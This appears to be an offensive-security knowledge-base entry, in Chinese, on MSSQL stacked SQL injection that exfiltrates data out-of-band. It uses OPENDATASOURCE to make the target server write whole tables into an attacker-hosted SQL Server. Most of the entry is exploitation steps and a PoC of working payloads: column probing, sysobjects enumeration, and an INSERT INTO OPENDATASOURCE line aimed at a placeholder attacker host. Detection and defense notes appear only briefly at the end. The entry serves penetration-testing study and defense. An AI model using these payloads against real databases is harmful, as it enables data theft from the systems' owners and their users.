---
id: web-generic-sqli-mssql-stacked-opendatasource-oob-exfil
title: MSSQL 堆叠注入 OPENDATASOURCE 跨库查询外带（反弹注入）：INSERT INTO OPENDATASOURCE(...).<db>.dbo.<表> SELECT 把库内数据推入攻击者自建 SQL Server 接收表
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-stacked-opendatasource-oob-exfil
tags:
- sqli
- mssql
- stacked-queries
- opendatasource
- oob
- data-exfiltration
- ad-hoc-distributed-queries
- sqloledb
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1311
  verified_at: '2026-12-15T21:38:15+08:00'
  notes: 已对照原文全文与7张图核对：union all select null,null,null 判3列、sysobjects xtype='U' 枚举用户表、攻击者自建接收表 CREATE table a、';insert into opendatasource('sqloledb','server=<host>,1433;uid=...;pwd=...;database=...').<db>.dbo.a select * from admin -- 堆叠外带、接收库 select * from a 取到1条含靶场flag记录，均与原文一致；原文无CVE/明确版本，未复跑
url: /docs/web/generic/sqli/web-generic-sqli-mssql-stacked-opendatasource-oob-exfil/
draft: false
kb_aliases:
- MSSQL 反弹注入
- OPENDATASOURCE 跨库查询
- OPENDATASOURCE 外带数据
- MSSQL OOB 带外注入
- 堆叠注入 insert into opendatasource
- sysobjects xtype U 枚举用户表
- sqloledb 跨库写入
---

## 一句话结论

MSSQL 注入点支持堆叠语句、目标 SQL Server 允许 `OPENDATASOURCE` 即席跨库查询且能出网连到攻击者可控的 MSSQL 服务器时，可用 `';insert into opendatasource('sqloledb','server=<host>,1433;uid=<login>;pwd=<pass>;database=<db>').<db>.dbo.<表> select * from <目标表> --` 让目标数据库把查询结果主动写入攻击者预先建好的接收表，在页面不回显/回显受限的情况下直接拿到库内数据（俗称「MSSQL 反弹注入」/OOB 带外外带）。

## 原理

- **`OPENDATASOURCE` 是即席（ad hoc）OLE DB 行集函数**：把连接串直接写在语句里，用四段式名字 `OPENDATASOURCE(provider, init_string).<database>.dbo.<table>` 就能访问远端 SQL Server 的库表，不需要预先建链接服务器（`sp_addlinkedserver`）。其 `provider` 原文用 `sqloledb`，`init_string` 形如 `server=<主机>,1433;uid=<登录>;pwd=<口令>;database=<库名>`。
- **开关**：`OPENDATASOURCE` 属于 `Ad Hoc Distributed Queries` 高级配置项管控范围。SQL Server 2005+ 该选项默认关闭，需要 `sp_configure 'show advanced options',1; RECONFIGURE; sp_configure 'Ad Hoc Distributed Queries',1; RECONFIGURE;`（需 sysadmin 或相应权限）后才能用；SQL Server 2000 等老版本默认可用。原文只强调「必须确保这个函数是开启的」。
- **堆叠注入提供写入点**：SQL Server 查询接口默认允许一个批次内用分号分隔多条语句，注入参数里 `;` 结束原查询后即可追加任意 `INSERT ... SELECT ...` 语句。原文注入点的原页面查询为 3 列（`id` 参数），先按 `' and 1=2 union all select null,null,null from admin --` 判列数并猜出 `admin` 表。
- **外带方向是目标推给攻击者**：`INSERT INTO <远端表> SELECT ...` 由目标 SQL Server 通过 sqloledb 主动连接攻击者的 MSSQL（`server=<攻击者主机>,1433`）并写入。攻击者只需事先在自己可控的 MSSQL 上建好与 `select * from admin` 列数、类型对齐的接收表（原文 `CREATE table a (id int,name1 char(255),name2 char(255),name3 char(255))`），注入成功后再 `select * from a;` 即可取数。
- **为什么单独成场景**：它不依赖 `xp_cmdshell` 等命令执行原语，也不要求页面回显完整数据，只需要「堆叠执行 + `OPENDATASOURCE` 可用 + 目标出网可达攻击者 1433」；在 union 回显被截断/过滤或盲注跑不动时，可一次性把整表数据推出。

## 触发条件

- MSSQL 注入点，且数据库连接支持堆叠查询（分号多语句）。
- `OPENDATASOURCE` 可用：SQL Server 2005+ 需 `Ad Hoc Distributed Queries` 已启用（默认关闭，需 sysadmin 或相应权限配置）；SQL Server 2000 等老版本默认可用。原文仅提「必须确保该函数是开启的」。
- 目标 SQL Server 主机能主动出网连到攻击者 MSSQL 服务器的 TCP 1433（同内网靶场直连即可，跨网需公网可达或云数据库）。
- 攻击者拥有可控的 MSSQL 服务器，并已预建与 `SELECT` 列数、类型匹配的接收表。
- 已知目标表名，或先用 `dbo.sysobjects where xtype='U'` 枚举用户表。

## 利用步骤

1. 确认注入与列数：`and 1=2`、`order by`、`union all` 等常规手法；原文 request 为 `?id=2' and 1=2 union all select null,null,null from admin --`，页面返回正常列头（3 列）说明列数匹配且 `admin` 表存在。
2. 枚举用户表：`' and 1=2 union all select id,null,null from dbo.sysobjects where xtype='U' --`——`dbo.sysobjects` 记录所有对象，`xtype='U'` 只看用户自建表（原文返回对象 id 列表）。
3. 准备接收端：登录自己的 MSSQL 管理面板建表 `CREATE table a (id int,name1 char(255),name2 char(255),name3 char(255));`，列数须与 `select * from admin` 的输出列一致。
4. 构造堆叠外带语句并放入注入参数：`;insert into opendatasource('sqloledb','server=<attacker_host>,1433;uid=<login>;pwd=<pass>;database=<db>').<db>.dbo.a select * from admin --`。
5. 到自己的接收库执行 `select * from a;`，数据已写入（原文截图 1 record，四列为 id/name1/name2/name3，含靶场 flag）。

## PoC

```text
# 判列数 + 猜表（页面 3 列）
' and 1=2 union all select null,null,null from admin --

# 枚举用户表（sysobjects.xtype='U'）
' and 1=2 union all select id,null,null from dbo.sysobjects where xtype='U' --

# 攻击者 MSSQL 侧预建接收表（列数与 select * from admin 一致）
CREATE table a (id int,name1 char(255),name2 char(255),name3 char(255));

# 堆叠注入：把 admin 全表推入攻击者库的接收表（OPENDATASOURCE 即席跨库查询）
';insert into opendatasource('sqloledb','server=<attacker_host>,1433;uid=<login>;pwd=<pass>;database=<db>').<db>.dbo.a select * from admin --

# 攻击者侧取数
select * from a;
```

```sql
-- 等价的独立语句形式（会话内验证）
INSERT INTO OPENDATASOURCE('SQLNCLI','Server=<attacker_host>,1433;UID=<login>;PWD=<pass>;Database=<db>').<db>.dbo.a
SELECT * FROM admin;
```

## 变体与关联

- 变体：provider 名按 SQL Server 版本/组件替换（`sqloledb` / `SQLNCLI` / `SQLNCLI11` / `MSOLEDBSQL`）；`OPENROWSET`、`OPENQUERY` 或预建 linked server 也能做同类跨库读写外带。
- 变体：被禁 `Ad Hoc Distributed Queries` 时，无堆叠注入可改走 DNS 带外或 `IF` 续写 INSERT 等路径；`sysobjects` 枚举也可换 `information_schema.tables`/`sys.tables`。
- 关联：[[web-generic-sqli-mssql-stacked-xp-cmdshell]]（同环境堆叠注入的命令执行）、[[web-generic-sqli-mssql-openrowset-bulk-arbitrary-file-read]]（同受 Ad Hoc Distributed Queries 管控的 OPENROWSET 用法）、[[web-generic-sqli-mssql-dns-oob-fn-xe-trace-file-unc]]（无堆叠时的 DNS 带外）、[[web-generic-sqli-mssql-if-conditional-insert-update-admin]]（无堆叠时用 IF 续写 INSERT）、[[web-generic-sqli-stacked-query-statement-chaining]]（MySQL 堆叠语句链）。

## 检测与防御

- 检测：数据库审计/错误日志出现 `OPENDATASOURCE`、`OPENROWSET`、`INSERT INTO OPENDATASOURCE`、`sysobjects`、`xtype`、`sp_configure 'Ad Hoc Distributed Queries'` 变更；`sqlservr.exe` 向外部主机发起 1433 出站连接。
- 防御：参数化查询消除注入入口；应用数据库账户最小权限、不给 sysadmin；保持 `Ad Hoc Distributed Queries` 关闭并用策略锁定；限制 SQL Server 主机出网（尤其 1433 到非授权主机）；对 `sp_configure` 变更与 ERRORLOG 告警。
